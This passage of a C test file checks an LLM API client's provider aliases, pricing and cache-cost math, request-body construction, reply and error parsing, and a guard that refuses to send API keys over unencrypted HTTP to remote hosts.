    p = provider_find("grok:grok-4.7", &model); CHECK(p && !strcmp(p->name, "xai"));
    p = provider_find("claude:claude-opus-5", &model); CHECK(p && p->style == PROVIDER_MESSAGES); CHECK_STR(model, "claude-opus-5");
    CHECK(provider_find("OpenAI:gpt-5.2", NULL) != NULL);
    p = provider_find("chatgpt:gpt-5.2", &model); CHECK(p && !strcmp(p->name, "openai")); CHECK_STR(model, "gpt-5.2");
    p = provider_find("google:gemini-4-neon", &model); CHECK(p && !strcmp(p->name, "google") && p->style == PROVIDER_CHAT_COMPLETIONS && !p->host); CHECK_STR(model, "gemini-4-neon");
    p = provider_find("Gemini:gemini-4-hydrogen", &model); CHECK(p && !strcmp(p->name, "google")); CHECK_STR(model, "gemini-4-hydrogen");   /* the alias people type */
    CHECK_STR(p->key_env, "GEMINI_API_KEY");
    unsetenv("GEMINI_BASE_URL"); CHECK_STR(provider_base_url(p), "https://generativelanguage.googleapis.com/v1beta/openai");
    setenv("GEMINI_BASE_URL", "http://127.0.0.1:9/gemini", 1); CHECK_STR(provider_base_url(p), "http://127.0.0.1:9/gemini"); unsetenv("GEMINI_BASE_URL");
    CHECK_STR(provider_chat_path(p), "/chat/completions");
    /* who can be the model doing the work: Anthropic by its API, OpenAI, xAI and Google by their row; DeepSeek, Kimi and added hosts only advise */
    CHECK(provider_works(provider_find("anthropic:x", NULL)) && provider_works(provider_find("openai:x", NULL)) && provider_works(provider_find("xai:x", NULL)) && provider_works(provider_find("gemini:x", NULL)));
    CHECK(!provider_works(provider_find("deepseek:x", NULL)) && !provider_works(provider_find("kimi:x", NULL)) && !provider_works(NULL));
    {
        char herr[160];
        CHECK(provider_host_add("works-test", "https://x.example/v1", NULL, herr, sizeof herr) == 0 && !provider_works(provider_find("works-test:x", NULL)));
        CHECK(provider_host_remove("works-test"));
    }
    /* the models of a list that a chat turn can use */
    const provider_def *gp = provider_find("google:x", NULL), *op = provider_find("openai:x", NULL), *ap = provider_find("anthropic:x", NULL);
    CHECK(provider_model_chat(gp, "gemini-4-neon") && provider_model_chat(gp, "gemini-3.8-flash") && provider_model_chat(gp, "gemini-2.5-pro"));
    CHECK(!provider_model_chat(gp, "gemini-embedding-2") && !provider_model_chat(gp, "gemini-3.8-flash-tts") && !provider_model_chat(gp, "gemini-3.1-flash-image")
          && !provider_model_chat(gp, "gemini-3.8-live") && !provider_model_chat(gp, "imagen-4.0-generate") && !provider_model_chat(gp, "veo-3.1-generate-preview")
          && !provider_model_chat(gp, "gemini-omni-1.2-flash") && !provider_model_chat(gp, "gemini-robotics-er-2-preview"));
    CHECK(provider_model_chat(op, "gpt-5.2") && provider_model_chat(op, "o3") && !provider_model_chat(op, "text-embedding-3-large") && !provider_model_chat(op, "whisper-1")
          && !provider_model_chat(op, "gpt-4o-mini-tts") && !provider_model_chat(op, "omni-moderation-latest") && !provider_model_chat(op, "gpt-4o-realtime-preview") && !provider_model_chat(op, "dall-e-3"));
    CHECK(provider_model_chat(ap, "claude-opus-5") && !provider_model_chat(gp, "") && !provider_model_chat(NULL, "gpt-5.2"));
    CHECK(!provider_find("qwen3:32b", NULL) && !provider_find("gpt-oss:120b-cloud", NULL) && !provider_find("xai:", NULL) && !provider_find(NULL, NULL));
    CHECK(provider_at(0) && !strcmp(provider_at(0)->name, "xai") && provider_at(0)->example && !provider_at(99) && !provider_at(-1));
    cJSON *ml = provider_parse_models("{\"data\":[{\"id\":\"claude-opus-5\",\"display_name\":\"Claude Opus 5\"},{\"id\":\"gpt-5.2\"},{\"object\":\"model\"}],\"has_more\":false}");
    CHECK(ml && cJSON_GetArraySize(ml) == 2);
    CHECK_STR(jstr_at(cJSON_GetArrayItem(ml, 0), "id"), "claude-opus-5"); CHECK_STR(jstr_at(cJSON_GetArrayItem(ml, 0), "name"), "Claude Opus 5");
    CHECK_STR(jstr_at(cJSON_GetArrayItem(ml, 1), "id"), "gpt-5.2"); CHECK(!jstr_at(cJSON_GetArrayItem(ml, 1), "name"));
    cJSON_Delete(ml);
    ml = provider_parse_models("{\"data\":[{\"id\":\"models/gemini-4-neon\"},{\"id\":\"gemini-4-hydrogen\"},{\"id\":\"models/\"}]}");   /* Gemini's list names every model "models/ID" */
    CHECK(ml && cJSON_GetArraySize(ml) == 3);
    CHECK_STR(jstr_at(cJSON_GetArrayItem(ml, 0), "id"), "gemini-4-neon"); CHECK_STR(jstr_at(cJSON_GetArrayItem(ml, 1), "id"), "gemini-4-hydrogen");
    CHECK_STR(jstr_at(cJSON_GetArrayItem(ml, 2), "id"), "models/");   /* nothing behind the prefix: left as it is */
    cJSON_Delete(ml);
    CHECK(!provider_parse_models("{\"error\":{\"message\":\"nope\"}}") && !provider_parse_models("not json") && !provider_parse_models(NULL));
    {   /* prices: the list by name or dated snapshot, and what /usage price sets */
        double pi = 0, po = 0;
        CHECK(model_price("anthropic:claude-opus-5", &pi, &po) == 1 && pi == 5 && po == 25);
        CHECK(model_price("claude:claude-opus-5-5", &pi, &po) == 1 && pi == 4 && po == 20);            /* the longer name wins, under either provider name */
        CHECK(model_price("anthropic:claude-haiku-5-5-20260901", &pi, &po) == 1 && pi == 0.10 && po == 0.50);
        CHECK(model_price("openai:gpt-5-mini", &pi, &po) == 1 && pi == 0.25 && po == 2);
        CHECK(model_price("openai:gpt-5-2025-08-07", &pi, &po) == 1 && pi == 1.25);
        CHECK(model_price("openai:gpt-5.9", &pi, &po) == 0 && model_price("openai:gpt-5-turbo", &pi, &po) == 0);   /* "gpt-5" says nothing about these */
        CHECK(model_price("xai:grok-4.7", &pi, &po) == 1 && pi == 2 && po == 6);
        CHECK(model_price("google:gemini-4-neon", &pi, &po) == 1 && pi == 3 && po == 15);
        CHECK(model_price("gemini:gemini-4-hydrogen", &pi, &po) == 1 && pi == 1.50 && po == 7.50);   /* under either name of the provider */
        CHECK(model_price("google:gemini-4-carbon", &pi, &po) == 1 && pi == 4 && po == 20);
        CHECK(model_price("google:gemini-4-neonx", &pi, &po) == 0 && model_price("google:gemini-9", &pi, &po) == 0);
        CHECK(model_cache_read_ratio("google:gemini-4-neon") == 0.05);
        CHECK(model_price("qwen3:32b", &pi, &po) == 0 && model_price("anthropic:claude-opus-5x", &pi, &po) == 0 && model_price(NULL, &pi, &po) == 0);
        /* prompt caching: a read costs a fraction of the input, a write more; the reply's usage splits them out */
        CHECK(model_cache_read_ratio("anthropic:claude-opus-5") == 0.10 && model_cache_read_ratio("claude:claude-sonnet-5-5") == 0.05);
        CHECK(model_cache_read_ratio("claude:claude-fable-5-1-20260901") == 0.025 && model_cache_read_ratio("xai:grok-4.7") == 0.25);
        /* OpenAI and xAI: their cached input at their own rate; a model with none is billed as input */
        CHECK(model_cache_read_ratio("openai:gpt-5.5-2026-07-01") == 0.10 && model_cache_read_ratio("openai:gpt-4.1-mini") == 0.25);
        CHECK(model_cache_read_ratio("openai:gpt-5.5-pro") == 1 && model_cache_read_ratio("xai:grok-4.5") == 0.15);
        { int kn = 0; double c = usage_cost_usd("openai:gpt-5.5", 1000000, 1000000, 800000, 0, &kn);   /* 200k at $5 = 1.0, 800k cached at $0.50 = 0.4, 1M out at $30 = 30 */
          CHECK(kn == 1 && c > 31.3999 && c < 31.4001); }
        CHECK(model_cache_write_ratio("anthropic:claude-opus-5") == 1.25 && model_cache_write_ratio("openai:gpt-5") == 1);
        { /* Opus 5 at $5 in / $25 out: 1M output, 100k plain input, 800k read, 100k written = 0.5 + 0.4 + 0.625 + 25 */
            int kn = 0; double c = usage_cost_usd("anthropic:claude-opus-5", 1000000, 1000000, 800000, 100000, &kn);
            CHECK(kn == 1 && c > 26.5249 && c < 26.5251);
            CHECK(usage_cost_usd("qwen3:32b", 1000, 1000, 0, 0, &kn) == 0 && kn == 0);
        }
        {
            chat_stats cst; char cerr[256];
            cJSON *cr = provider_turn_reply("anthropic:claude-opus-5", "{\"content\":[{\"type\":\"text\",\"text\":\"hi\"}],\"stop_reason\":\"end_turn\","
                "\"usage\":{\"input_tokens\":10,\"cache_read_input_tokens\":500,\"cache_creation_input_tokens\":40,\"output_tokens\":5}}", 200, &cst, cerr, sizeof cerr);
            CHECK(cr != NULL && cst.prompt_tokens == 550 && cst.cache_read == 500 && cst.cache_write == 40 && cst.eval_tokens == 5);
            cJSON_Delete(cr);
        }
        {
            chat_stats ost; char oerr[256];
            char *otxt = provider_parse_reply("openai:gpt-5.5", "{\"choices\":[{\"message\":{\"content\":\"hi\"},\"finish_reason\":\"stop\"}],"
                "\"usage\":{\"prompt_tokens\":1000,\"completion_tokens\":7,\"prompt_tokens_details\":{\"cached_tokens\":800}}}", 200, &ost, oerr, sizeof oerr);
            CHECK(otxt && !strcmp(otxt, "hi"));
            CHECK(ost.prompt_tokens == 1000 && ost.cache_read == 800 && ost.eval_tokens == 7);
            free(otxt);
        }
        price_set("grok:grok-4.7", 3, 9);
        CHECK(model_price("xai:grok-4.7", &pi, &po) == 2 && pi == 3 && po == 9);
        price_set("xai:grok-4.7", -1, -1);
        CHECK(model_price("xai:grok-4.7", &pi, &po) == 1 && pi == 2);
    }
    p = provider_find("openai:x", NULL);
    unsetenv("OPENAI_BASE_URL"); CHECK_STR(provider_base_url(p), "https://api.openai.com/v1");
    setenv("OPENAI_BASE_URL", "http://127.0.0.1:9/v1", 1); CHECK_STR(provider_base_url(p), "http://127.0.0.1:9/v1"); unsetenv("OPENAI_BASE_URL");
    CHECK_STR(provider_base_url(provider_find("anthropic:x", NULL)), "https://api.anthropic.com");

    /* what each can be set to */
    model_info mi;
    provider_parse_model("openai:gpt-5.2", "{\"id\":\"gpt-5.2\",\"object\":\"model\"}", &mi);
    CHECK(mi.thinking && mi.think_off && !mi.think_on && mi.n_think_levels == 6 && !strcmp(mi.think_levels[0], "minimal") && !strcmp(mi.think_levels[5], "max"));
    CHECK(mi.context_length == 0 && mi.max_output == 0);
    provider_parse_model("google:gemini-4-neon", "{\"name\":\"models/gemini-4-neon\"}", &mi);
    CHECK(mi.thinking && mi.think_declared && !mi.think_off && !mi.think_on && mi.n_think_levels == 5 && !strcmp(mi.think_levels[0], "minimal") && !strcmp(mi.think_levels[4], "xhigh"));
    CHECK(mi.context_length == 1048576 && mi.max_output == 65536);   /* the models page: the endpoint does not say */
    CHECK_STR(effort_resolve(&mi, "max", NULL), "xhigh");
    CHECK(effort_supported(&mi, "off") == 0);   /* Gemini 3 and 4 cannot stop thinking */
    provider_parse_model("xai:grok-4.7", NULL, &mi);
    CHECK(mi.context_length == 0 && mi.max_output == 0);   /* a window nobody told us: unknown, not guessed */
    CHECK(mi.thinking && mi.n_think_levels == 4 && !strcmp(mi.think_levels[3], "xhigh"));
    CHECK_STR(effort_resolve(&mi, "max", NULL), "xhigh");   /* as hard as it goes, in its own name */
    const char *OPUS = "{\"id\":\"claude-opus-5\",\"max_input_tokens\":1000000,\"max_tokens\":128000,\"capabilities\":{"
        "\"thinking\":{\"supported\":true,\"types\":{\"enabled\":{\"supported\":false},\"adaptive\":{\"supported\":true}}},"
        "\"effort\":{\"supported\":true,\"low\":{\"supported\":true},\"medium\":{\"supported\":true},\"high\":{\"supported\":true},\"xhigh\":{\"supported\":true},\"max\":{\"supported\":true}}}}";
    provider_parse_model("anthropic:claude-opus-5", OPUS, &mi);
    CHECK(mi.context_length == 1000000 && mi.think_adaptive && !mi.think_budget && mi.n_think_levels == 5 && !mi.think_off && !strcmp(mi.think_default, "high"));
    CHECK(mi.tools && mi.max_output == 128000);   /* the endpoint's max_tokens is the reply cap; tools are on for a Messages model */
    model_info opus = mi;
    const char *HAIKU = "{\"id\":\"claude-haiku-4-5\",\"max_input_tokens\":200000,\"capabilities\":{"
        "\"thinking\":{\"supported\":true,\"types\":{\"enabled\":{\"supported\":true},\"adaptive\":{\"supported\":false}}},\"effort\":{\"supported\":false}}}";
    provider_parse_model("anthropic:claude-haiku-4-5", HAIKU, &mi);
    CHECK(mi.think_budget && !mi.think_adaptive && mi.n_think_levels == 0 && mi.think_off && mi.think_on && !strcmp(mi.think_default, "off"));
    CHECK(mi.tools && mi.max_output == 0);   /* this fixture names no max_tokens, so the cap stays the general one */
    model_info haiku = mi;
    provider_parse_model("anthropic:claude-x", "{\"id\":\"claude-x\"}", &mi);   /* a proxy that says nothing: nothing is sent that it might refuse */
    CHECK(!mi.thinking && !mi.think_adaptive);

    /* Chat Completions */
    model_info oai; provider_parse_model("openai:gpt-5.2", NULL, &oai);
    provider_request rq = { "SYS", "BRIEF", 16000, "high", NULL, 0 };
    char *body = provider_request_body("openai:gpt-5.2", &oai, &rq);
    cJSON *j = cJSON_Parse(body);
    CHECK_STR(jstr_at(j, "model"), "gpt-5.2");
    CHECK_STR(jstr_at(j, "messages.0.role"), "system"); CHECK_STR(jstr_at(j, "messages.0.content"), "SYS");
    CHECK_STR(jstr_at(j, "messages.1.role"), "user"); CHECK_STR(jstr_at(j, "messages.1.content"), "BRIEF");
    CHECK(cJSON_GetNumberValue(jget(j, "max_completion_tokens")) == 16000 && !jget(j, "max_tokens"));   /* the name reasoning models take */
    CHECK_STR(jstr_at(j, "reasoning_effort"), "high");
    CHECK(!jget(j, "stream") && !jget(j, "tools") && !jget(j, "temperature"));
    cJSON_Delete(j); free(body);
    rq.effort = "off"; body = provider_request_body("openai:gpt-5.2", &oai, &rq); j = cJSON_Parse(body);
    CHECK_STR(jstr_at(j, "reasoning_effort"), "none"); cJSON_Delete(j); free(body);
    rq.effort = NULL; body = provider_request_body("openai:gpt-5.2", &oai, &rq); j = cJSON_Parse(body);
    CHECK(!jget(j, "reasoning_effort")); cJSON_Delete(j); free(body);   /* left to the model */

    /* the Messages API */
    rq.effort = "xhigh";
    body = provider_request_body("anthropic:claude-opus-5", &opus, &rq); j = cJSON_Parse(body);
    CHECK_STR(jstr_at(j, "model"), "claude-opus-5"); CHECK_STR(jstr_at(j, "system"), "SYS");
    CHECK(cJSON_GetArraySize(jget(j, "messages")) == 1); CHECK_STR(jstr_at(j, "messages.0.role"), "user");
    CHECK(cJSON_GetNumberValue(jget(j, "max_tokens")) == 16000);
    CHECK_STR(jstr_at(j, "thinking.type"), "adaptive"); CHECK_STR(jstr_at(j, "output_config.effort"), "xhigh");
    CHECK_STR(jstr_at(j, "fallbacks"), "default"); CHECK(provider_fallbacks("anthropic:claude-opus-5"));
    CHECK(provider_fallbacks("anthropic:claude-sonnet-5-5") && !provider_fallbacks("anthropic:claude-sonnet-5"));
    CHECK(!provider_fallbacks("anthropic:claude-haiku-5-5") && !provider_fallbacks("ollama:qwen3:32b"));
    CHECK(!jget(j, "temperature") && !jget(j, "thinking.budget_tokens"));
    cJSON_Delete(j); free(body);
    rq.effort = NULL;
    body = provider_request_body("anthropic:claude-sonnet-5", &opus, &rq); j = cJSON_Parse(body);
    CHECK_STR(jstr_at(j, "thinking.type"), "adaptive"); CHECK(!jget(j, "output_config") && !jget(j, "fallbacks"));   /* no effort: the API's own; no fallbacks where there are none */
    cJSON_Delete(j); free(body);
    rq.effort = "on";
    body = provider_request_body("anthropic:claude-haiku-4-5", &haiku, &rq); j = cJSON_Parse(body);
    CHECK_STR(jstr_at(j, "thinking.type"), "enabled"); CHECK(cJSON_GetNumberValue(jget(j, "thinking.budget_tokens")) == 8000 && !jget(j, "output_config"));
    cJSON_Delete(j); free(body);
    rq.effort = NULL;
    body = provider_request_body("anthropic:claude-haiku-4-5", &haiku, &rq); j = cJSON_Parse(body);
    CHECK(!jget(j, "thinking")); cJSON_Delete(j); free(body);

    /* answers */
    chat_stats st; char err[512];
    memset(&st, 0, sizeof st);
    char *t = provider_parse_reply("openai:gpt-5.2", "{\"choices\":[{\"message\":{\"role\":\"assistant\",\"content\":\"ADVICE: read it\"},\"finish_reason\":\"stop\"}],"
                                   "\"usage\":{\"prompt_tokens\":1200,\"completion_tokens\":300}}", 200, &st, err, sizeof err);
    CHECK_STR(t, "ADVICE: read it"); CHECK(st.prompt_tokens == 1200 && st.eval_tokens == 300); CHECK_STR(st.done_reason, "stop"); free(t);
    memset(&st, 0, sizeof st);
    t = provider_parse_reply("xai:grok-4.7", "{\"choices\":[{\"message\":{\"content\":\"\"},\"finish_reason\":\"length\"}]}", 200, &st, err, sizeof err);
    CHECK_STR(t, ""); CHECK_STR(st.done_reason, "length"); free(t);   /* spent it all thinking: an empty answer, cut */
    t = provider_parse_reply("openai:gpt-5.2", "{\"choices\":[{\"message\":{\"content\":null,\"refusal\":\"I can't help with that.\"},\"finish_reason\":\"stop\"}]}", 200, &st, err, sizeof err);
    CHECK(!t && strstr(err, "declined") && strstr(err, "can't help"));
    memset(&st, 0, sizeof st);
    t = provider_parse_reply("anthropic:claude-opus-5", "{\"content\":[{\"type\":\"thinking\",\"thinking\":\"\",\"signature\":\"x\"},{\"type\":\"text\",\"text\":\"Verdict: \"},{\"type\":\"text\",\"text\":\"fine.\"}],"
                             "\"stop_reason\":\"end_turn\",\"usage\":{\"input_tokens\":900,\"cache_read_input_tokens\":100,\"output_tokens\":42}}", 200, &st, err, sizeof err);
    CHECK_STR(t, "Verdict: fine."); CHECK(st.prompt_tokens == 1000 && st.eval_tokens == 42); free(t);
    memset(&st, 0, sizeof st);
    t = provider_parse_reply("anthropic:claude-opus-5", "{\"content\":[{\"type\":\"text\",\"text\":\"Half an ans\"}],\"stop_reason\":\"max_tokens\"}", 200, &st, err, sizeof err);
    CHECK_STR(t, "Half an ans"); CHECK_STR(st.done_reason, "length"); free(t);
    t = provider_parse_reply("anthropic:claude-fable-5-1", "{\"content\":[],\"stop_reason\":\"refusal\",\"stop_details\":{\"type\":\"refusal\",\"category\":\"cyber\"}}", 200, &st, err, sizeof err);
    CHECK(!t && strstr(err, "declined") && strstr(err, "cyber"));
    /* errors say what to do about them, and never how the key reads */
    t = provider_parse_reply("anthropic:claude-opus-5", "{\"type\":\"error\",\"error\":{\"type\":\"authentication_error\",\"message\":\"invalid x-api-key\"}}", 401, &st, err, sizeof err);
    CHECK(!t && strstr(err, "ANTHROPIC_API_KEY") && strstr(err, "invalid x-api-key"));
    t = provider_parse_reply("xai:grok-9", "{\"code\":\"Some resource has not been found\",\"error\":\"The model grok-9 does not exist.\"}", 404, &st, err, sizeof err);
    CHECK(!t && strstr(err, "does not know a model 'grok-9'") && strstr(err, "does not exist"));
    /* the answers the real APIs give a wrong key: xAI says 400; OpenAI echoes a masked piece of the key, which goes no further */
    t = provider_parse_reply("xai:grok-4.7", "{\"code\":\"Client specified an invalid argument\",\"error\":\"Incorrect API key provided. You can obtain an API key from https://console.x.ai.\"}", 400, &st, err, sizeof err);
    CHECK(!t && strstr(err, "xAI refused the key in XAI_API_KEY (400"));
    t = provider_parse_reply("openai:gpt-5.2", "{\"error\":{\"message\":\"Incorrect API key provided: sk-proj-********wxyz. You can find your API key at https://platform.openai.com/account/api-keys.\",\"type\":\"invalid_request_error\",\"code\":\"invalid_api_key\"}}", 401, &st, err, sizeof err);
    CHECK(!t && strstr(err, "refused the key in OPENAI_API_KEY") && !strstr(err, "wxyz") && !strstr(err, "sk-proj") && strstr(err, "Incorrect API key provided. You can find your API key"));
    t = provider_parse_reply("openai:gpt-5.2", "{\"error\":{\"message\":\"Rate limit\\nreached\",\"type\":\"requests\"}}", 429, &st, err, sizeof err);
    CHECK(!t && strstr(err, "rate-limiting") && !strchr(err, '\n'));
    t = provider_parse_reply("openai:gpt-5.2", "<html>bad gateway</html>", 502, &st, err, sizeof err);
    CHECK(!t && strstr(err, "answered 502") && strstr(err, "bad gateway"));

    /* a key goes over TLS or stays on this machine */
    setenv("OPENAI_API_KEY", "sk-test", 1);
    setenv("OPENAI_BASE_URL", "http://proxy.lan:4000/v1", 1);
    CHECK(provider_model_info("openai:gpt-5.2", &mi, err, sizeof err) == -1 && strstr(err, "OPENAI_BASE_URL is plain http to another machine (proxy.lan)") && strstr(err, "unencrypted"));
    setenv("OPENAI_BASE_URL", "proxy.lan:4000/v1", 1);   /* no scheme: libcurl would send it as http */
    CHECK(provider_model_info("openai:gpt-5.2", &mi, err, sizeof err) == -1 && strstr(err, "(proxy.lan)"));
    setenv("OPENAI_BASE_URL", "http://127.evil.example/v1", 1);   /* a name that merely starts like a loopback address */
    CHECK(provider_model_info("openai:gpt-5.2", &mi, err, sizeof err) == -1 && strstr(err, "(127.evil.example)"));
    setenv("OPENAI_BASE_URL", "http://proxy.lan:4000/v1", 1);
    bool ab0; t = provider_chat("openai:gpt-5.2", &oai, &rq, &st, &ab0, err, sizeof err);
    CHECK(!t && !ab0 && strstr(err, "unencrypted"));
    setenv("OPENAI_BASE_URL", "http://10.0.0.5/v1", 1);
    CHECK(provider_model_info("openai:gpt-5.2", &mi, err, sizeof err) == -1 && strstr(err, "(10.0.0.5)"));
    setenv("OPENAI_BASE_URL", "http://[fd00::1]:8080/v1", 1);
    CHECK(provider_model_info("openai:gpt-5.2", &mi, err, sizeof err) == -1 && strstr(err, "([fd00::1])"));
    setenv("OPENAI_BASE_URL", "http://localhost:1/v1", 1);   /* this machine: allowed, and so it is tried (and nothing listens there) */
    CHECK(provider_model_info("openai:gpt-5.2", &mi, err, sizeof err) == 1 && !strstr(err, "unencrypted"));
    setenv("OPENAI_BASE_URL", "http://[::1]:1/v1", 1);
    CHECK(provider_model_info("openai:gpt-5.2", &mi, err, sizeof err) == 1 && !strstr(err, "unencrypted"));
    setenv("OPENAI_BASE_URL", "https://127.0.0.1:1/v1", 1);
    CHECK(provider_model_info("openai:gpt-5.2", &mi, err, sizeof err) == 1 && !strstr(err, "unencrypted"));
    unsetenv("OPENAI_BASE_URL"); unsetenv("OPENAI_API_KEY");

    /* without a key there is no request at all */
    unsetenv("XAI_API_KEY");
    CHECK(provider_model_info("xai:grok-4.7", &mi, err, sizeof err) == -1 && strstr(err, "XAI_API_KEY is not set"));
    bool ab; t = provider_chat("xai:grok-4.7", &mi, &rq, &st, &ab, err, sizeof err);
    CHECK(!t && !ab && strstr(err, "XAI_API_KEY is not set"));

    /* a working-model turn: the stored conversation stays user / assistant / tool; the wire is Messages */
    cJSON *tools = cJSON_Parse("[{\"type\":\"function\",\"function\":{\"name\":\"bash\",\"description\":\"run\",\"parameters\":{\"type\":\"object\",\"properties\":{\"command\":{\"type\":\"string\"}}}}},"
                               "{\"type\":\"function\",\"function\":{\"name\":\"advisor\",\"description\":\"ask\",\"parameters\":{\"type\":\"object\"}}}]");
    cJSON *msgs = cJSON_Parse("[{\"role\":\"system\",\"content\":\"SYS\"},{\"role\":\"user\",\"content\":\"do the thing\"},"
                              "{\"role\":\"assistant\",\"content\":\"Running it.\",\"tool_calls\":[{\"id\":\"toolu_bash\",\"function\":{\"name\":\"bash\",\"arguments\":\"{\\\"command\\\":\\\"echo hi\\\"}\"}}]},"
                              "{\"role\":\"tool\",\"tool_name\":\"bash\",\"tool_call_id\":\"toolu_bash\",\"content\":\"hi\"},{\"role\":\"user\",\"content\":\"and now?\"}]");
    body = provider_turn_body("anthropic:claude-haiku-4-5", &haiku, msgs, tools, 64000, NULL, false, -1, true);
    j = cJSON_Parse(body);
    CHECK_STR(jstr_at(j, "model"), "claude-haiku-4-5");
    CHECK(cJSON_IsTrue(jget(j, "stream")) && cJSON_GetNumberValue(jget(j, "max_tokens")) == 64000);
    CHECK(cJSON_IsArray(jget(j, "system")) && !jget(j, "thinking") && !jget(j, "output_config") && !jget(j, "fallbacks"));
    CHECK_STR(jstr_at(j, "system.0.type"), "text"); CHECK_STR(jstr_at(j, "system.0.text"), "SYS");
    CHECK_STR(jstr_at(j, "system.0.cache_control.type"), "ephemeral");
    CHECK_STR(jstr_at(j, "tools.0.name"), "bash"); CHECK(jget(j, "tools.0.input_schema.properties.command") && !jget(j, "tools.0.function"));
    CHECK(cJSON_GetArraySize(jget(j, "messages")) == 3);   /* the tool result and the next user line are one user message */
    CHECK_STR(jstr_at(j, "messages.0.content.0.text"), "do the thing");
    CHECK_STR(jstr_at(j, "messages.1.content.0.text"), "Running it.");
    CHECK_STR(jstr_at(j, "messages.1.content.1.type"), "tool_use"); CHECK_STR(jstr_at(j, "messages.1.content.1.id"), "toolu_bash");
    CHECK_STR(jstr_at(j, "messages.1.content.1.input.command"), "echo hi");
    CHECK_STR(jstr_at(j, "messages.2.content.0.type"), "tool_result"); CHECK_STR(jstr_at(j, "messages.2.content.0.tool_use_id"), "toolu_bash");
    CHECK_STR(jstr_at(j, "messages.2.content.0.content"), "hi"); CHECK_STR(jstr_at(j, "messages.2.content.1.text"), "and now?");
    CHECK_STR(jstr_at(j, "messages.2.content.1.cache_control.type"), "ephemeral");
    cJSON_Delete(j); free(body);

    /* a reply with thinking is stored as blocks and sent back unchanged, cache breakpoint on the copy */
    memset(&st, 0, sizeof st);
    cJSON *msg = provider_turn_reply("anthropic:claude-haiku-4-5",
        "{\"content\":[{\"type\":\"thinking\",\"thinking\":\"weighing\",\"signature\":\"sig\"},{\"type\":\"text\",\"text\":\"Running it.\"},"
        "{\"type\":\"tool_use\",\"id\":\"toolu_1\",\"name\":\"bash\",\"input\":{\"command\":\"echo hi\"}}],\"stop_reason\":\"tool_use\","
        "\"usage\":{\"input_tokens\":10,\"cache_creation_input_tokens\":3,\"cache_read_input_tokens\":7,\"output_tokens\":4}}",
        200, &st, err, sizeof err);
    CHECK_STR(jstr_at(msg, "role"), "assistant"); CHECK_STR(jstr_at(msg, "content"), "Running it.");
    CHECK_STR(jstr_at(msg, "tool_calls.0.id"), "toolu_1"); CHECK_STR(jstr_at(msg, "tool_calls.0.function.name"), "bash");
    CHECK_STR(jstr_at(msg, "tool_calls.0.function.arguments"), "{\"command\":\"echo hi\"}");
    CHECK_STR(jstr_at(msg, "provider_content.0.type"), "thinking"); CHECK_STR(jstr_at(msg, "provider_content.0.thinking"), "weighing");
    CHECK_STR(jstr_at(msg, "provider_content.0.signature"), "sig"); CHECK_STR(jstr_at(msg, "provider_content.2.id"), "toolu_1");
    CHECK(st.prompt_tokens == 20 && st.eval_tokens == 4); CHECK_STR(st.done_reason, "stop");
    cJSON *follow = cJSON_Parse("[{\"role\":\"user\",\"content\":\"go\"}]");
    cJSON_AddItemToArray(follow, msg);
    body = provider_turn_body("anthropic:claude-haiku-4-5", &haiku, follow, tools, 64000, NULL, false, -1, false);
    j = cJSON_Parse(body);
    CHECK_STR(jstr_at(j, "messages.1.content.0.type"), "thinking"); CHECK_STR(jstr_at(j, "messages.1.content.0.thinking"), "weighing");
    CHECK_STR(jstr_at(j, "messages.1.content.0.signature"), "sig"); CHECK_STR(jstr_at(j, "messages.1.content.2.id"), "toolu_1");
    CHECK_STR(jstr_at(j, "messages.1.content.2.cache_control.type"), "ephemeral");
    CHECK(!jget(msg, "provider_content.0.cache_control") && !jget(msg, "provider_content.2.cache_control"));   /* the stored blocks are not the copy */
    cJSON_Delete(j); free(body); cJSON_Delete(follow);

    /* quiet: no thinking and no effort, even on a model that would otherwise send both. A real level still goes out when asked */
    body = provider_turn_body("anthropic:claude-opus-5", &opus, msgs, NULL, 256, NULL, false, -1, false);
    j = cJSON_Parse(body);
    CHECK(cJSON_IsFalse(jget(j, "stream")) && !jget(j, "thinking") && !jget(j, "output_config"));
    CHECK_STR(jstr_at(j, "fallbacks"), "default");   /* opus still asks for a fallback model; that is not thinking */
    cJSON_Delete(j); free(body);
    body = provider_turn_body("anthropic:claude-opus-5", &opus, msgs, NULL, 32000, "xhigh", true, -1, false);
    j = cJSON_Parse(body);
    CHECK_STR(jstr_at(j, "thinking.type"), "adaptive"); CHECK_STR(jstr_at(j, "output_config.effort"), "xhigh");
    cJSON_Delete(j); free(body);
    body = provider_turn_body("anthropic:claude-haiku-4-5", &haiku, msgs, NULL, 64000, NULL, true, -1, false);
    j = cJSON_Parse(body);
    CHECK_STR(jstr_at(j, "thinking.type"), "enabled"); CHECK(cJSON_GetNumberValue(jget(j, "thinking.budget_tokens")) == 32000);
    CHECK(!jget(j, "output_config") && !jget(j, "fallbacks"));
    cJSON_Delete(j); free(body);

    /* extended thinking refuses a temperature: it goes out only when no thinking object does */
    body = provider_turn_body("anthropic:claude-opus-5", &opus, msgs, NULL, 32000, NULL, true, 0.2, false);
    j = cJSON_Parse(body);
    CHECK_STR(jstr_at(j, "thinking.type"), "adaptive"); CHECK(!jget(j, "temperature"));
    cJSON_Delete(j); free(body);
    body = provider_turn_body("anthropic:claude-haiku-4-5", &haiku, msgs, NULL, 64000, NULL, true, 0.2, false);
    j = cJSON_Parse(body);
    CHECK_STR(jstr_at(j, "thinking.type"), "enabled"); CHECK(!jget(j, "temperature"));
    cJSON_Delete(j); free(body);
    body = provider_turn_body("anthropic:claude-haiku-4-5", &haiku, msgs, NULL, 64000, NULL, false, 0.2, false);
    j = cJSON_Parse(body);
    CHECK(!jget(j, "thinking") && cJSON_GetNumberValue(jget(j, "temperature")) > 0.19);
    cJSON_Delete(j); free(body);

    /* a call the request is not offering (the advisor, once it was turned off) goes out as text, or the next call is a 400 */
    cJSON *bash_only = cJSON_Parse("[{\"type\":\"function\",\"function\":{\"name\":\"bash\",\"description\":\"run\",\"parameters\":{\"type\":\"object\"}}}]");
    cJSON *dem = cJSON_Parse("[{\"role\":\"user\",\"content\":\"ask\"},"
                             "{\"role\":\"assistant\",\"content\":\"\",\"tool_calls\":[{\"id\":\"call_adv_1\",\"function\":{\"name\":\"advisor\",\"arguments\":{\"question\":\"why\"}}}]},"
                             "{\"role\":\"tool\",\"tool_name\":\"advisor\",\"tool_call_id\":\"call_adv_1\",\"content\":\"advice text\"}]");
    body = provider_turn_body("anthropic:claude-haiku-4-5", &haiku, dem, bash_only, 64000, NULL, false, -1, false);
    j = cJSON_Parse(body);
    CHECK_STR(jstr_at(j, "messages.1.content.0.type"), "text");
